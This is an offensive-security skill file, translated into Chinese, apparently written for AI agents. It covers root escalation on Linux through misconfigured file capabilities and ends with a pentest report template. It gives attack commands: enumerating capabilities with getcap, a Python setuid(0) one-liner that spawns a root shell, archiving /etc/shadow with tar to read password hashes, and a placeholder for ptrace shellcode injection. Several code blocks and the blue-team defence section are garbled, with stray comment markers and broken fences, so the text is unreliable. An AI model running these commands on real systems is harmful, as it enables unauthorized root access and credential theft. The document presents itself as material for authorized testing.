---
name: linux-capabilities-privesc
title: Linux Capabilities 权限提升
description: 识别并利用配置错误的 Linux Capabilities。本技能涵盖攻击者如何在不依赖 SUID 二进制或内核漏洞的情况下，通过滥用分配给普通文件的过多能力（如 cap_dac_read_search、cap_sys_ptrace 或 cap_setuid）将权限提升至 root。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [linux, capabilities, privilege-escalation, local-privesc, cap_setuid, tar]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/privilege-escalation/linux-capabilities-privesc/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Linux Capabilities 权限提升

## 使用场景
- 在获取低权限 shell 后的 Linux 系统后渗透阶段。
- 当标准权限提升向量（sudoers、SUID 二进制、cron 任务）没有结果时。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了合适的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：枚举文件 Capabilities

```bash
# getcap -r / 2>/dev/null

# ```

### 阶段 2：利用 cap_setuid（例如 Python、Perl、Tar）

```bash
# # python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# ```

### 阶段 3：利用 cap_dac_read_search（例如 Tar）

```bash
# # tar -cvf shadow.tar /etc/shadow
tar -xvf shadow.tar
cat etc/shadow
```

### 阶段 4：利用 cap_sys_ptrace（进程注入）

```bash
# inject_shellcode $(pidof root_process)
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[运行 getcap ] --> B{发现 Capabilities ]}
    B -->|是| C[匹配 Capability ]
    B -->|否| D[检查其它向量 ]
    C --> E[执行权限提升 ]
```

## 🔵 蓝队检测与防御
- **定期审计文件 Capabilities**：**最小权限原则**：**移除开发工具**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Linux Capabilities 权限提升 —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- HackTricks：[Linux Capabilities](https://book.hacktricks.xyz/linux-hardening/privilege-escalation/linux-capabilities)
- GTFOBins：[GTFOBins Capabilities](https://gtfobins.github.io/#+capabilities)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/privilege-escalation/linux-capabilities-privesc/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
